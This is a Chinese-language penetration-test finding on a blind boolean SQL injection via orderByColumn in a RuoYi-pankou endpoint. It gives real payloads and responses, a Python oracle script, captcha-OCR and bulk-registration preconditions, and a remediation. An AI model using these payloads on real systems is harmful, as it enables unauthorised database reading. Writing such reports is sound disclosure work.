# RuoYi-pankou /ruoyi-pankou/odds/list orderByColumn 盲布尔 SQL 注入

## 1. 结论与影响面

- 注入点：`POST /ruoyi-pankou/odds/list` 的 query 参数 `orderByColumn`（与控制分页的 `pageNum/pageSize/isAsc` 同级）。
- 成因：排序字段被直接拼进 `ORDER BY`，过滤只依赖 PageHelper 的 `SQL_PATTERN` 字符白名单。
- 白名单**拦住**：`( ) ' " = < >  %` 与 SQL 注释符（`--`、`#`）。
- 白名单**放行**：`LIKE / AND / OR / XOR / DIV`、`0x...` 十六进制字面量、`_` 单字符通配符、niladic 函数（`current_user`、`user()`、`database()` 等）、逗号、点、空格、字母数字。
- oracle 形态：表达式作为**行级排序权重**参与排序。真 → 行序被改写；假 → 表达式恒 0，退回自然序。用返回 `data` 的 md5 做两值判读。
- 上限（为什么是 low）：没有括号和引号 ⇒ 不能子查询、不能 `INTO OUTFILE`、不能 `SLEEP()`，只能读当前结果集列与 niladic 函数，无法跨表外带、无法 RCE。

## 2. 前置条件

1. 任意自助注册会员即可（图形码可 OCR，同一码可多次注册），`POST /ruoyi-pankou/login/validLogin` 取 JWT。
2. 请求体是 RSA+AES 信封（下文 JSON 均为**解密后的明文**）：
   - `GET /ruoyi-pankou/login/public-key` → RSA 公钥 PEM；
   - `fp = base64(rand16)`, `dp = base64(rand16)`；
   - `encryptedKey = base64(RSA_PKCS1v15(fp))`；
   - `encryptedData = base64(AES-128-CBC(plaintext_json, key=b64decode(fp), iv=b64decode(dp)))`；
   - `iv = dp`。
3. 直连目标：`requests(trust_env=False)` 或 `curl --noproxy '*'`，避免代理页造成假响应。
4. 请求间隔 ≥1s，`pageNum/pageSize/isAsc` 固定不变。

## 3. 复现步骤（真实请求与回显）

统一 body（信封）：`{"encryptedKey":..., "encryptedData":..., "iv":...}`，里面明文是 `{"token":"<会员JWT>"}`。

| # | orderByColumn | data 的 md5 | 含义 |
|---|---|---|---|
| 0 | （不传） | `224dd61b…` | 自然序基线 |
| 1 | `czbh like 0x31` | `63869e2b…` | 表达式被求值（0x31='1'），行级排序被改写 |
| 2 | `czbh like 0x31 and 1` | `63869e2b…` | 真分支 |
| 3 | `czbh like 0x31 and 0` | `224dd61b…` | 假分支 = 自然序基线 ⇒ oracle 成立 |
| 4 | `czbh like 0x31 and current_user like 0x25` | `63869e2b…` | 0x25='%'，niladic 函数可求值 |
| 5 | `czbh like 0x31 and current_user like 0x257a7a7a7a7a7a7a2525` | `224dd61b…` | '%zzzzzz%'，阴性对照 |
| 6 | `czbh like 0x31 and current_user like 0x254025` | `63869e2b…` | '%@%' 为真 ⇒ 连接账号含 '@' |
| 7 | `1` | `356e5fc726…` | 按第 1 列排序（另一条有效路径） |
| 8 | `rand()` / `extractvalue(1,concat(0x7e,user()))` / `xzbh>5` | `{"encryptedResp":""}` | 括号/=/尖括号被白名单拒 |

对 `current_user` 的补充阴性对照：`'%root%'`、`'%ruoyi%'`、`'%@localhost%'` 全部落到假分支（`224dd61b…`），说明读到的确实是真实的服务端连接账号，不是回退默认值。

## 4. 通用 oracle 脚本骨架

```python
def probe(expr, jwt):
    # expr 只能用 [A-Za-z0-9_ ,.] 加空格，再自行 urlencode
    url = (f"https://{HOST}/ruoyi-pankou/odds/list"
           f"?pageNum=1&pageSize=10&orderByColumn={quote(expr)}&isAsc=asc")
    r = session.post(url, json=envelope({"token": jwt}))   # session trust_env=False
    data = decrypt(r.json())["data"]
    return md5(json.dumps(data, sort_keys=True).encode()).hexdigest()

TRUE_MD5  = probe("czbh like 0x31 and 1", jwt)   # 或用一次已知真值标定
FALSE_MD5 = probe("czbh like 0x31 and 0", jwt)   # 与自然序基线相同

def is_true(cond_expr):
    return probe(f"czbh like 0x31 and ({cond_expr})" if False else
                 f"czbh like 0x31 and {cond_expr}", jwt) == TRUE_MD5
    # 注意：不能真的加括号，上面只是说明语义

def hexlit(s):      # 'abc' -> 0x616263
    return "0x" + s.encode().hex()

# 读 niladic 函数前缀
is_true(f"current_user like {hexlit('%')}")
# 逐字符二分/枚举：
#   对每个候选 c 测 current_user like 0x25||c 是不行的（无 || 拼接）
#   只能枚举整串：current_user like 0x25<c_hex>0x25
```

字符枚举约束：**不能用 `LIKE 'prefix%'` 的引号写法**，只能把整个模式编成 `0x` 十六进制字面量，再靠 `_`（单字符通配）和 `%`（在 hex 里写 `0x25`）表达通配。

## 5. 已知边界（别浪费时间）

- `rand()`、`extractvalue()`、任何带 `(` `)` 的调用 → 空 `encryptedResp`，不是注入成功也不是注入失败。
- 无 `=` `<` `>` ⇒ 数值比较要靠 `LIKE` / `DIV` 变通。
- 无括号 ⇒ 不能 `(SELECT ...)`，不能读 `mysql.user`、不能 `load_file`、不能 `INTO OUTFILE`。
- 无引号 ⇒ 字符串只能 `0x` 十六进制表达。
- 无注释符 ⇒ 不能截断 `ORDER BY` 后面的子句。
- 结果集随分页参数漂移会让 md5 失真，务必固定 `pageNum/pageSize/isAsc`；加 `orderByColumn` 前后各跑一次基线确认基线未变。

## 6. 修复建议

`orderByColumn` 必须走列名白名单映射（`Map<String,String> ALLOWED_COLUMNS`），不要用正则去"过滤字符"；同时 `isAsc` 只接受 `asc|desc` 枚举。